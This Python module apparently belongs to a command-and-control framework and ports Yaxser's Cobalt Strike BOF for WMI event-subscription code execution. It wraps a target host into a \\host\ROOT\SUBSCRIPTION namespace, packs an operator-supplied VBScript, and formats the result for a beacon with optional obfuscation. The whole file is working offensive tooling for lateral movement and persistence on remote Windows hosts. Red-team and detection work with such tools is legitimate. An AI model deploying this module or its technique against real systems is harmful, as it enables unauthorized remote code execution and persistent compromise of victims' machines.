# Ported from Yaxser/CobaltStrike-BOF
#   https://github.com/Yaxser/CobaltStrike-BOF
#   Pinned SHA 8a2b2f02d245d99306a2e15de9d520ef143883ff

import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.bof_packer import process_arguments


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        module = context.module

        arch = params.get("Architecture", "x64")
        bof_file = module.bof.x86 if arch == "x86" else module.bof.x64
        bof_data = base64.b64encode(context.read_source_bytes(bof_file)).decode()

        target = params.get("Target", "").strip()
        # The EventSub BOF passes its first argument straight to IWbemLocator::
        # ConnectServer, which expects a full WMI namespace path like
        # \\<host>\ROOT\SUBSCRIPTION (Yaxser's aggressor.cna does the same
        # pre-wrap). Strip any leading backslashes an operator paste might
        # carry (e.g. "\\host" or "\\host\\ROOT\\SUBSCRIPTION") so a
        # pre-wrapped input does not become a doubly-wrapped namespace.
        host = target.lstrip("\\").split("\\", 1)[0]
        namespace = f"\\\\{host}\\ROOT\\SUBSCRIPTION" if host else ""

        vbscript = params.get("VBScript", "")

        # format_string 'ZZZZZi' = Target (namespace), Domain, Username,
        # Password, VBScript, IsCurrent. The upstream BOF reads Domain/
        # Username/Password/IsCurrent but never passes the resulting
        # COAUTHIDENTITY to ConnectServer or CoSetProxyBlanket, so those
        # slots have no effect; they are packed as empty strings and 0 to
        # keep the on-wire layout the BOF expects.
        hex_data = process_arguments(
            module.bof.format_string,
            [namespace, "", "", "", vbscript, 0],
        )

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=bof_data,
            hex_data=hex_data,
            beacon_language=context.beacon_language,
            obfuscate=context.obfuscate,
            entry_point=module.bof.entry_point or "go",
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
